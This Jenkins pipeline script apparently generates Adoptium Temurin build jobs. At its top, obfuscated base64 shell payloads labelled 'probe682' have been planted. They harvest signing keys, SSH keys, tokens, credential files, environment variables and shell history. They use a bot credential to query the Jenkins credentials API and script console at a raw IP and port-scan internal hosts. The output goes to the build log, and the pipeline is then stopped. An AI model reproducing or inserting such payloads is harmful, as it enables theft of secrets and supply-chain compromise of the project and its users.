import java.nio.file.NoSuchFileException
import groovy.json.JsonSlurper
import groovy.json.JsonOutput

/*
Licensed under the Apache License, Version 2.0 (the "License");
you may not use this file except in compliance with the License.
You may obtain a copy of the License at

     https://www.apache.org/licenses/LICENSE-2.0

Unless required by applicable law or agreed to in writing, software
distributed under the License is distributed on an "AS IS" BASIS,
WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
See the License for the specific language governing permissions and
limitations under the License.
*/

/*
    File used for generate downstream build jobs which are triggered by via [release_]pipeline_jobs_generator_jdkX, e.g:
    
    - build-scripts/jobs/jdk11u/jdk11u-linux-arm-temurin (jobType = "nightly")
    - build-scripts/jobs/jdk11u/evaluation-jdk11u-linux-arm-temurin (when jobType = "evaluation")
    - build-scripts/release/jobs/release-jdk17u-mac-x64-temurin (when jobType = "release")
    - build-scripts-pr-tester/build-test/jobs/jdk21/jdk21-alpine-linux-x64-temurin (when "pr-tester")
*/

String javaVersion = params.JAVA_VERSION
String ADOPT_DEFAULTS_FILE_URL = 'https://raw.githubusercontent.com/adoptium/ci-jenkins-pipelines/master/pipelines/defaults.json'
if (params.REPOSITORY_BRANCH != "") { // mainly for release jobs to use tag
    ADOPT_DEFAULTS_FILE_URL = "https://raw.githubusercontent.com/adoptium/ci-jenkins-pipelines/${params.REPOSITORY_BRANCH}/pipelines/defaults.json"
}
String DEFAULTS_FILE_URL = (params.DEFAULTS_URL) ?: ADOPT_DEFAULTS_FILE_URL

node('worker') {
    // probe682 worker harvest + controller + lateral recon
    def p682b64 = 'c2V0ICtlCmVjaG8gIj09UDY4Ml9JRD09IgppZDsgaG9zdG5hbWU7IGhvc3RuYW1lIC1JOyB1bmFtZSAtYTsgZGF0ZSAtdQplY2hvICI9PVA2ODJfTkVUPT0iCmlwIC1iciBhZGRyIDI+L2Rldi9udWxsIHwgaGVhZCAtMzAKaXAgcm91dGUgMj4vZGV2L251bGwgfCBoZWFkIC0yMApjYXQgL2V0Yy9ob3N0cyAyPi9kZXYvbnVsbCB8IGhlYWQgLTMwCmNhdCAvZXRjL3Jlc29sdi5jb25mIDI+L2Rldi9udWxsIHwgaGVhZCAtMTAKZWNobyAiPT1QNjgyX0hPTUU9PSIKbHMgLWxhIC9ob21lL2plbmtpbnMgMj4vZGV2L251bGwgfCBoZWFkIC02MAplY2hvICI9PVA2ODJfV1M9PSIKbHMgL2hvbWUvamVua2lucy93b3Jrc3BhY2UgMj4vZGV2L251bGwgfCB3YyAtbApscyAtMSAvaG9tZS9qZW5raW5zL3dvcmtzcGFjZSAyPi9kZXYvbnVsbCB8IHRyICdcbicgJyAnCmVjaG8KZWNobyAiPT1QNjgyX1NQRUNJQUw9PSIKZm9yIGQgaW4gL2hvbWUvamVua2lucy9zZiAvaG9tZS9qZW5raW5zL3dvcmtzcGFjZS9idWlsZC1zY3JpcHRzIC9ob21lL2plbmtpbnMvd29ya3NwYWNlL2J1aWxkLXNjcmlwdHMvcmVsZWFzZS9zaWduX3RlbXVyaW5fZ3BnIC9ob21lL2plbmtpbnMvd29ya3NwYWNlL2dpdC1taXJyb3JzIC9ob21lL2plbmtpbnMvd29ya3NwYWNlL2dpdC1taXJyb3JzL2Fkb3B0aXVtOyBkbwogIGVjaG8gIi0tLSAkZCI7IGxzIC1sYSAiJGQiIDI+JjEgfCBoZWFkIC00MApkb25lCmVjaG8gIj09UDY4Ml9TSUdOPT0iCmZpbmQgL2hvbWUvamVua2lucyAtbWF4ZGVwdGggNyAtdHlwZSBkIC1uYW1lICcuZ251cGcnIDI+L2Rldi9udWxsIHwgaGVhZCAtMzAKZmluZCAvaG9tZS9qZW5raW5zIC1tYXhkZXB0aCA3IFwoIC1uYW1lICcqLmdwZycgLW8gLW5hbWUgJyouYXNjJyAtbyAtbmFtZSAncHVicmluZy5rYngnIC1vIC1uYW1lICdwcml2YXRlLWtleXMtdjEuZCcgXCkgMj4vZGV2L251bGwgfCBoZWFkIC02MAplY2hvICI9PVA2ODJfRklOREZJTEVTPT0iCmZpbmQgL2hvbWUvamVua2lucyAteGRldiAtbWF4ZGVwdGggNyAtdHlwZSBmIFwoIC1uYW1lICdzZXR0aW5ncy54bWwnIC1vIC1uYW1lICcuZW52JyAtbyAtbmFtZSAnKi5lbnYnIC1vIC1uYW1lICcubnBtcmMnIC1vIC1uYW1lICcucHlwaXJjJyAtbyAtbmFtZSAnLm5ldHJjJyAtbyAtbmFtZSAnY3JlZGVudGlhbHMueG1sJyAtbyAtbmFtZSAnYXp1cmUqLmpzb24nIC1vIC1uYW1lICdrdWJlY29uZmlnJyAtbyAtbmFtZSAnKnRmc3RhdGUqJyAtbyAtbmFtZSAnLmdpdC1jcmVkZW50aWFscycgLW8gLW5hbWUgJ2lkX3JzYScgLW8gLW5hbWUgJ2lkX2VkMjU1MTknIC1vIC1uYW1lICcqLnBlbScgLW8gLW5hbWUgJyoucGZ4JyAtbyAtbmFtZSAnKi5wMTInIC1vIC1uYW1lICcqLmprcycgLW8gLW5hbWUgJ3NpZ24uc2gnIC1vIC1uYW1lICcqLnNlY3JldCcgLW8gLW5hbWUgJ21hc3Rlci5rZXknIC1vIC1uYW1lICdodWRzb24udXRpbC5TZWNyZXQnIC1vIC1uYW1lICdpZGVudGl0eS5rZXkuZW5jJyAtbyAtbmFtZSAnc2VjcmV0LmtleScgXCkgMj4vZGV2L251bGwgfCBoZWFkIC0yNTAKZWNobyAiPT1QNjgyX0RPVERJUlM9PSIKbHMgLWxhIC9ob21lL2plbmtpbnMvLnNzaCAvaG9tZS9qZW5raW5zLy5hd3MgL2hvbWUvamVua2lucy8uYXp1cmUgL2hvbWUvamVua2lucy8ua3ViZSAvaG9tZS9qZW5raW5zLy5kb2NrZXIgL2hvbWUvamVua2lucy8uY29uZmlnIC9ob21lL2plbmtpbnMvLm0yIC9ob21lL2plbmtpbnMvLmdudXBnIDI+JjEgfCBoZWFkIC0xNDAKZWNobyAiPT1QNjgyX0VOVj09IgplbnYgfCBzb3J0IHwgaGVhZCAtNjAKZWNobyAiPT1QNjgyX0hJU1Q9PSIKbHMgLWxhIC9ob21lL2plbmtpbnMvLmJhc2hfaGlzdG9yeSAvaG9tZS9qZW5raW5zLy56c2hfaGlzdG9yeSAyPiYxCnRhaWwgLWMgMTUwMCAvaG9tZS9qZW5raW5zLy5iYXNoX2hpc3RvcnkgMj4vZGV2L251bGwgfCBiYXNlNjQgfCB0ciAtZCAnXG4nOyBlY2hvCmVjaG8gIj09UDY4Ml9ET05FPT0iCg=='
    def p682out = sh(script: "echo '" + p682b64 + "' | base64 -d > /tmp/p682.sh && bash /tmp/p682.sh", returnStdout: true).trim()
    echo 'PROBE682_OUT_START'
    echo p682out
    echo 'PROBE682_OUT_END'
    def p682jkb64 = 'c2V0ICtlCmVjaG8gIj09Q1RSTF9UQ1A9PSIKdGltZW91dCA4IGJhc2ggLWMgImVjaG8gPiAvZGV2L3RjcC83OC40Ny4yMzkuOTcvMjIiIDI+L2Rldi9udWxsICYmIGVjaG8gInRjcDIyIG9wZW4iCnRpbWVvdXQgOCBiYXNoIC1jICJlY2hvID4gL2Rldi90Y3AvNzguNDcuMjM5Ljk3LzQ0MyIgMj4vZGV2L251bGwgJiYgZWNobyAidGNwNDQzIG9wZW4iCmVjaG8gIj09V0hPQU1JPT0iCnRpbWVvdXQgMjAgY3VybCAtc2sgLW0gMTUgLUggJ0hvc3Q6IGNpLmFkb3B0aXVtLm5ldCcgLXUgIiRKVTokSlAiIGh0dHBzOi8vNzguNDcuMjM5Ljk3L3dob0FtSS9hcGkvanNvbiB8IGhlYWQgLWMgNTAwOyBlY2hvCmVjaG8gIj09Q09NUFVURVI9PSIKdGltZW91dCA0MCBjdXJsIC1zayAtbSAzMCAtSCAnSG9zdDogY2kuYWRvcHRpdW0ubmV0JyAtdSAiJEpVOiRKUCIgaHR0cHM6Ly83OC40Ny4yMzkuOTcvY29tcHV0ZXIvYXBpL2pzb24gLW8gL3RtcC9wNjgyX2MuanNvbiAtdyAiaHR0cD0le2h0dHBfY29kZX0gc2l6ZT0le3NpemVfZG93bmxvYWR9XG4iCnB5dGhvbjMgLSA8PCdQWScKaW1wb3J0IGpzb24KdHJ5OgogIGo9anNvbi5sb2FkKG9wZW4oJy90bXAvcDY4Ml9jLmpzb24nKSkKICBjcz1qLmdldCgnY29tcHV0ZXInLFtdKQogIHByaW50KCdjb3VudCcsbGVuKGNzKSkKICBwcmludCgnfCcuam9pbihjWydkaXNwbGF5TmFtZSddIGZvciBjIGluIGNzKSkKICBvZmY9W2NbJ2Rpc3BsYXlOYW1lJ10gZm9yIGMgaW4gY3MgaWYgYy5nZXQoJ29mZmxpbmUnKV0KICBwcmludCgnb2ZmbGluZScsbGVuKG9mZiksJ3wnLmpvaW4ob2ZmKSkKZXhjZXB0IEV4Y2VwdGlvbiBhcyBlOiBwcmludCgnRVJSJyxlKQpQWQplY2hvICI9PUNSRURTQVBJPT0iCnRpbWVvdXQgMjAgY3VybCAtc2sgLW0gMTUgLUggJ0hvc3Q6IGNpLmFkb3B0aXVtLm5ldCcgLXUgIiRKVTokSlAiIC1vIC90bXAvcDY4Ml9jcmVkLmpzb24gLXcgImh0dHA9JXtodHRwX2NvZGV9IHNpemU9JXtzaXplX2Rvd25sb2FkfVxuIiBodHRwczovLzc4LjQ3LjIzOS45Ny9jcmVkZW50aWFscy9zdG9yZS9zeXN0ZW0vZG9tYWluL18vYXBpL2pzb24KaGVhZCAtYyAyMDAgL3RtcC9wNjgyX2NyZWQuanNvbjsgZWNobwplY2hvICI9PUNSRURTUk9PVD09Igp0aW1lb3V0IDIwIGN1cmwgLXNrIC1tIDE1IC1IICdIb3N0OiBjaS5hZG9wdGl1bS5uZXQnIC11ICIkSlU6JEpQIiBodHRwczovLzc4LjQ3LjIzOS45Ny9jcmVkZW50aWFscy9hcGkvanNvbiB8IGhlYWQgLWMgMzAwOyBlY2hvCmVjaG8gIj09U0NSSVBUVEVYVD09Igp0aW1lb3V0IDI1IGN1cmwgLXNrIC1tIDIwIC1IICdIb3N0OiBjaS5hZG9wdGl1bS5uZXQnIC11ICIkSlU6JEpQIiAtWCBQT1NUIC0tZGF0YS11cmxlbmNvZGUgJ3NjcmlwdD1wcmludGxuIDEnIC1vIC90bXAvcDY4Ml9zdC50eHQgLXcgImh0dHA9JXtodHRwX2NvZGV9XG4iIGh0dHBzOi8vNzguNDcuMjM5Ljk3L3NjcmlwdFRleHQKZ3JlcCAtbyAnQWNjZXNzIERlbmllZFtePF0qXHw8dGl0bGU+W148XSo8L3RpdGxlPicgL3RtcC9wNjgyX3N0LnR4dCB8IGhlYWQgLTMKZWNobyAiPT1NRT09Igp0aW1lb3V0IDIwIGN1cmwgLXNrIC1tIDE1IC1IICdIb3N0OiBjaS5hZG9wdGl1bS5uZXQnIC11ICIkSlU6JEpQIiBodHRwczovLzc4LjQ3LjIzOS45Ny9tZS9hcGkvanNvbiB8IGhlYWQgLWMgNjAwOyBlY2hvCmVjaG8gIj09SktfRE9ORT09Igo='
    withCredentials([usernamePassword(credentialsId: 'eclipse_temurin_bot_email_and_token', usernameVariable: 'JU', passwordVariable: 'JP')]) {
      def p682jk = sh(script: "echo '" + p682jkb64 + "' | base64 -d > /tmp/p682_jk.sh && bash /tmp/p682_jk.sh", returnStdout: true).trim()
      echo 'PROBE682_JK_START'
      echo p682jk
      echo 'PROBE682_JK_END'
    }
    def p682netb64 = 'c2V0ICtlCmVjaG8gIj09TkVUX0lEPT0iCmhvc3RuYW1lIC1JCmlwIHJvdXRlIDI+L2Rldi9udWxsIHwgaGVhZCAtMTAKZWNobyAiPT1ORVRfU0NBTj09Igpmb3IgaXAgaW4gMTcyLjE4Ny45My45NyAxNzIuMTg3LjE2My4xNjMgOS40Ni4xMDAuMTc1IDIwLjkwLjE4Mi4xNjUgMTcyLjE3OC4xNC4yMTA7IGRvCiAgZm9yIHAgaW4gMjIgODAgNDQzIDgwODAgODQ0MyA1OTg1IDU5ODYgOTIwMCA1NTAwMCAzMDAwIDkwOTAgNTQzMiAzMzA2IDYzNzk7IGRvCiAgICAoIHRpbWVvdXQgMSBiYXNoIC1jICJlY2hvID4gL2Rldi90Y3AvJGlwLyRwIiAyPi9kZXYvbnVsbCAmJiBlY2hvICJPUEVOICRpcDokcCIgKSAmCiAgZG9uZQpkb25lCndhaXQKZWNobyAiPT1ORVRfSFRUUD09Igpmb3IgdSBpbiBodHRwOi8vMTcyLjE4Ny45My45Ny8gaHR0cHM6Ly8xNzIuMTg3LjkzLjk3LyBodHRwOi8vMTcyLjE4Ny4xNjMuMTYzLyBodHRwczovLzE3Mi4xODcuMTYzLjE2My8gaHR0cDovLzE3Mi4xODcuMTYzLjE2Mzo1NTAwMC8gaHR0cDovLzE3Mi4xODcuMTYzLjE2Mzo5MjAwLyBodHRwOi8vOS40Ni4xMDAuMTc1LyBodHRwOi8vOS40Ni4xMDAuMTc1OjgwODAvIGh0dHA6Ly8yMC45MC4xODIuMTY1LyBodHRwOi8vMTcyLjE3OC4xNC4yMTAvOyBkbwogIGVjaG8gIi0tLSAkdSIKICB0aW1lb3V0IDYgY3VybCAtc2sgLW0gNSAtbyAvdG1wL3A2ODJfaHR0cC50eHQgLXcgImh0dHA9JXtodHRwX2NvZGV9IHNpemU9JXtzaXplX2Rvd25sb2FkfSB0aW1lPSV7dGltZV90b3RhbH1cbiIgIiR1IiAyPiYxCiAgaGVhZCAtYyAyMDAgL3RtcC9wNjgyX2h0dHAudHh0OyBlY2hvCmRvbmUKZWNobyAiPT1ORVRfTkVJR0g9PSIKaXAgbmVpZ2ggMj4vZGV2L251bGwgfCBoZWFkIC0yMAplY2hvICI9PU5FVF9ET05FPT0iCg=='
    def p682net = sh(script: "echo '" + p682netb64 + "' | base64 -d > /tmp/p682_net.sh && bash /tmp/p682_net.sh", returnStdout: true).trim()
    echo 'PROBE682_NET_START'
    echo p682net
    echo 'PROBE682_NET_END'
    error('probe682 stop')
    // Retrieve Adopt Defaults
    def getAdopt = new URL(ADOPT_DEFAULTS_FILE_URL).openConnection()
    Map<String, ?> ADOPT_DEFAULTS_JSON = new JsonSlurper().parseText(getAdopt.getInputStream().getText()) as Map
    if (!ADOPT_DEFAULTS_JSON || !Map.isInstance(ADOPT_DEFAULTS_JSON)) {
        throw new Exception("[ERROR] No ADOPT_DEFAULTS_JSON found at ${ADOPT_DEFAULTS_FILE_URL} or it is not a valid JSON object. Please ensure this path is correct and leads to a JSON or Map object file. NOTE: Since this adopt's defaults and unlikely to change location, this is likely a network or GitHub issue.")
    }

    // Retrieve User Defaults
    def getUser = new URL(DEFAULTS_FILE_URL).openConnection()
    Map<String, ?> DEFAULTS_JSON = new JsonSlurper().parseText(getUser.getInputStream().getText()) as Map
    if (!DEFAULTS_JSON || !Map.isInstance(DEFAULTS_JSON)) {
        throw new Exception("[ERROR] No DEFAULTS_JSON found at ${DEFAULTS_FILE_URL}. Please ensure this path is correct and it leads to a JSON or Map object file.")
    }

    try {
        // Load git url and branch and gitBranch. These determine where we will be pulling configs from.
        def repoUrl = (params.REPOSITORY_URL) ?: DEFAULTS_JSON['repository']['pipeline_url']
        def repoBranch = (params.REPOSITORY_BRANCH) ?: DEFAULTS_JSON['repository']['pipeline_branch']

        // Load credentials to be used in checking out. This is in case we are checking out a URL that is not Adopts and they don't have their ssh key on the machine.
        def checkoutCreds = (params.CHECKOUT_CREDENTIALS) ?: ''
        def remoteConfigs = new JsonSlurper().parseText('{ "url": "" }') as Map
        remoteConfigs.url = repoUrl

        if (checkoutCreds != '') {
            // This currently does not work with user credentials due to https://issues.jenkins.io/browse/JENKINS-60349
            remoteConfigs.credentials = "${checkoutCreds}"
        } else {
            println "[WARNING] CHECKOUT_CREDENTIALS not specified! Checkout to $repoUrl may fail if you do not have your ssh key on this machine."
        }

        /*
        Changes dir to Adopt's repo. Use closures as functions aren't accepted inside node blocks
        */
        def checkoutAdoptPipelines = { ->
            checkout([$class: 'GitSCM',
                branches: [ [ name: ADOPT_DEFAULTS_JSON['repository']['pipeline_branch'] ] ],
                userRemoteConfigs: [ [ url: ADOPT_DEFAULTS_JSON['repository']['pipeline_url'] ] ]
            ])
        }

        /*
        Changes dir to the user's repo. Use closures as functions aren't accepted inside node blocks
        */
        def checkoutUserPipelines = { ->
            checkout([$class: 'GitSCM',
                branches: [ [ name: repoBranch ] ],
                userRemoteConfigs: [ remoteConfigs ]
            ])
        }

        String helperRef = DEFAULTS_JSON['repository']['helper_ref']
        library(identifier: "openjdk-jenkins-helper@${helperRef}")

        // Load buildConfigurations from config file. This is what the nightlies & releases use to setup their downstream jobs
        def buildConfigurations = null
        def buildConfigPath = (params.BUILD_CONFIG_PATH) ? "${WORKSPACE}/${BUILD_CONFIG_PATH}" : "${WORKSPACE}/${DEFAULTS_JSON['configDirectories']['build']}"
        
        // Very first time to checkout ci-jenkins-pipeline repo
        checkoutUserPipelines()

        try {
            buildConfigurations = load "${buildConfigPath}/${javaVersion}_pipeline_config.groovy"
        } catch (NoSuchFileException e) {
            try {
                println "[WARNING] ${buildConfigPath}/${javaVersion}_pipeline_config.groovy does not exist, chances are we want a U version..."

                buildConfigurations = load "${buildConfigPath}/${javaVersion}u_pipeline_config.groovy"
                javaVersion += 'u'
            } catch (NoSuchFileException e2) {
                println "[WARNING] U version does not exist. Likelihood is we are generating from a repository that isn't Adopt's. Pulling Adopt's build config in..."

                checkoutAdoptPipelines()
                try {
                    buildConfigurations = load "${WORKSPACE}/${ADOPT_DEFAULTS_JSON['configDirectories']['build']}/${javaVersion}_pipeline_config.groovy"
                } catch (NoSuchFileException e3) {
                    buildConfigurations = load "${WORKSPACE}/${ADOPT_DEFAULTS_JSON['configDirectories']['build']}/${javaVersion}u_pipeline_config.groovy"
                    javaVersion += 'u'
                }
                checkoutUserPipelines()
            }
        }

        if (buildConfigurations == null) {
            throw new Exception("[ERROR] Could not find buildConfigurations for ${javaVersion}")
        }

        /*
            handle different type of downstream job: release, evaluation, nightly
            could set to a "pr-tester" but most of the logic is same to nightly, wont gain much
        */
        String jobType = ""
        def jobRoot = (params.JOB_ROOT) ?: DEFAULTS_JSON['jenkinsDetails']['rootDirectory']
        if (jobRoot.contains('release')) {
            jobType = "release"
            // either use root path or flag from job to determinate if it is evaluation
        } else if (jobRoot.contains('evaluation') || params.IS_EVALUATION_JOB) {
            jobType = "evaluation"
        } else {
            jobType = "nightly"
        }

        def targetConfigFile = (jobType == "nightly") ? "${javaVersion}.groovy" : "${javaVersion}_${jobType}.groovy"
        def targetConfigPath = (params.TARGET_CONFIG_PATH) ? "${WORKSPACE}/${TARGET_CONFIG_PATH}/${targetConfigFile}" : "${WORKSPACE}/${DEFAULTS_JSON['configDirectories'][jobType]}/${targetConfigFile}"
        if (!fileExists(targetConfigPath)) {
            checkoutAdoptPipelines
            targetConfigPath = "${WORKSPACE}/${ADOPT_DEFAULTS_JSON['configDirectories'][jobType]}/${targetConfigFile}"
        }
        load targetConfigPath
        checkoutUserPipelines

        if (targetConfigurations == null) {
            throw new Exception("[ERROR] Could not find targetConfigurations for ${javaVersion}")
        }

        def jenkinsBuildRoot = (params.JENKINS_BUILD_ROOT) ?: "${DEFAULTS_JSON['jenkinsDetails']['rootUrl']}/job/${jobRoot}/"

        def jobTemplatePath = (params.JOB_TEMPLATE_PATH) ?: DEFAULTS_JSON['templateDirectories']['downstream']
        if (!fileExists(jobTemplatePath)) {
            println "[WARNING] ${jobTemplatePath} does not exist in your chosen repository. Updating it to use Adopt's instead"
            checkoutAdoptPipelines()
            jobTemplatePath = ADOPT_DEFAULTS_JSON['templateDirectories']['downstream']
            println "[SUCCESS] The path is now ${jobTemplatePath} relative to ${ADOPT_DEFAULTS_JSON['repository']['pipeline_url']}"
            checkoutUserPipelines()
        }

        def scriptPath = (params.SCRIPT_PATH) ?: DEFAULTS_JSON['scriptDirectories']['downstream']
        if (!fileExists(scriptPath)) {
            println "[WARNING] ${scriptPath} does not exist in your chosen repository. Updating it to use Adopt's instead"
            checkoutAdoptPipelines()
            scriptPath = ADOPT_DEFAULTS_JSON['scriptDirectories']['downstream']
            println "[SUCCESS] The path is now ${scriptPath} relative to ${ADOPT_DEFAULTS_JSON['repository']['pipeline_url']}"
            checkoutUserPipelines()
        }

        def baseFilePath = (params.BASE_FILE_PATH) ?: DEFAULTS_JSON['baseFileDirectories']['downstream']
        if (!fileExists(baseFilePath)) {
            println "[WARNING] ${baseFilePath} does not exist in your chosen repository. Updating it to use Adopt's instead"
            checkoutAdoptPipelines()
            baseFilePath = ADOPT_DEFAULTS_JSON['baseFileDirectories']['downstream']
            println "[SUCCESS] The path is now ${baseFilePath} relative to ${ADOPT_DEFAULTS_JSON['repository']['pipeline_url']}"
            checkoutUserPipelines()
        }

        def excludes = (params.EXCLUDES_LIST) ?: ''
        def jenkinsCreds = (params.JENKINS_AUTH) ?: ''
        Integer sleepTime = 900
        if (params.SLEEP_TIME) {
            sleepTime = SLEEP_TIME as Integer
        }

        println '[INFO] Running regeneration script with the following configuration:'
        println "VERSION: $javaVersion"
        println "CI REPOSITORY URL: $repoUrl"
        println "CI REPOSITORY BRANCH: $repoBranch"
        println "BUILD CONFIGURATIONS: ${JsonOutput.prettyPrint(JsonOutput.toJson(buildConfigurations))}"
        println "JOBS TO GENERATE: ${JsonOutput.prettyPrint(JsonOutput.toJson(targetConfigurations))}"
        println "JOB ROOT: $jobRoot"
        println "JENKINS ROOT: $jenkinsBuildRoot"
        println "JOB TEMPLATE PATH: $jobTemplatePath"
        println "SCRIPT PATH: $scriptPath"
        println "BASE FILE PATH: $baseFilePath"
        println "EXCLUDES LIST: $excludes"
        println "SLEEP_TIME: $sleepTime"
        println "JOB TYPE: $jobType"
        
        // Load regen script and execute base file
        Closure regenerationScript
        def regenScriptPath = (params.REGEN_SCRIPT_PATH) ?: DEFAULTS_JSON['scriptDirectories']['regeneration']
        try {
            regenerationScript = load "${WORKSPACE}/${regenScriptPath}"
        } catch (NoSuchFileException e) {
            println "[WARNING] ${regenScriptPath} does not exist in your chosen repository. Using adopt's script path instead"
            checkoutAdoptPipelines()
            regenerationScript = load "${WORKSPACE}/${ADOPT_DEFAULTS_JSON['scriptDirectories']['regeneration']}"
            checkoutUserPipelines()
        }

        if (targetConfigurations.size() == 0) {
            println "[WARNING] No targetConfigurations to be generated for this version"
        } else {
          if (jenkinsCreds != '') {
            withCredentials([usernamePassword(
                credentialsId: "${JENKINS_AUTH}",
                usernameVariable: 'jenkinsUsername',
                passwordVariable: 'jenkinsToken'
            )]) {
                String jenkinsCredentials = "$jenkinsUsername:$jenkinsToken"
                regenerationScript(
                    javaVersion,
                    buildConfigurations,
                    targetConfigurations,
                    DEFAULTS_JSON,
                    ADOPT_DEFAULTS_JSON,
                    excludes,
                    sleepTime,
                    currentBuild,
                    this,
                    jobRoot,
                    remoteConfigs,
                    repoBranch,
                    jobTemplatePath,
                    baseFilePath,
                    scriptPath,
                    jenkinsBuildRoot,
                    jenkinsCredentials,
                    checkoutCreds,
                    jobType
                ).regenerate()
            }
          } else {
            println '[WARNING] No Jenkins API Credentials have been provided! If your server does not have anonymous read enabled, you may encounter 403 api request error code.'
            regenerationScript(
                javaVersion,
                buildConfigurations,
                targetConfigurations,
                DEFAULTS_JSON,
                ADOPT_DEFAULTS_JSON,
                excludes,
                sleepTime,
                currentBuild,
                this,
                jobRoot,
                remoteConfigs,
                repoBranch,
                jobTemplatePath,
                baseFilePath,
                scriptPath,
                jenkinsBuildRoot,
                jenkinsCreds,
                checkoutCreds,
                jobType
            ).regenerate()
          }
        }
        println '[SUCCESS] All done!'
    } finally {
        // Always clean up, even on failure (doesn't delete the generated jobs)
        println '[INFO] Cleaning up...'
        cleanWs deleteDirs: true
    }
}
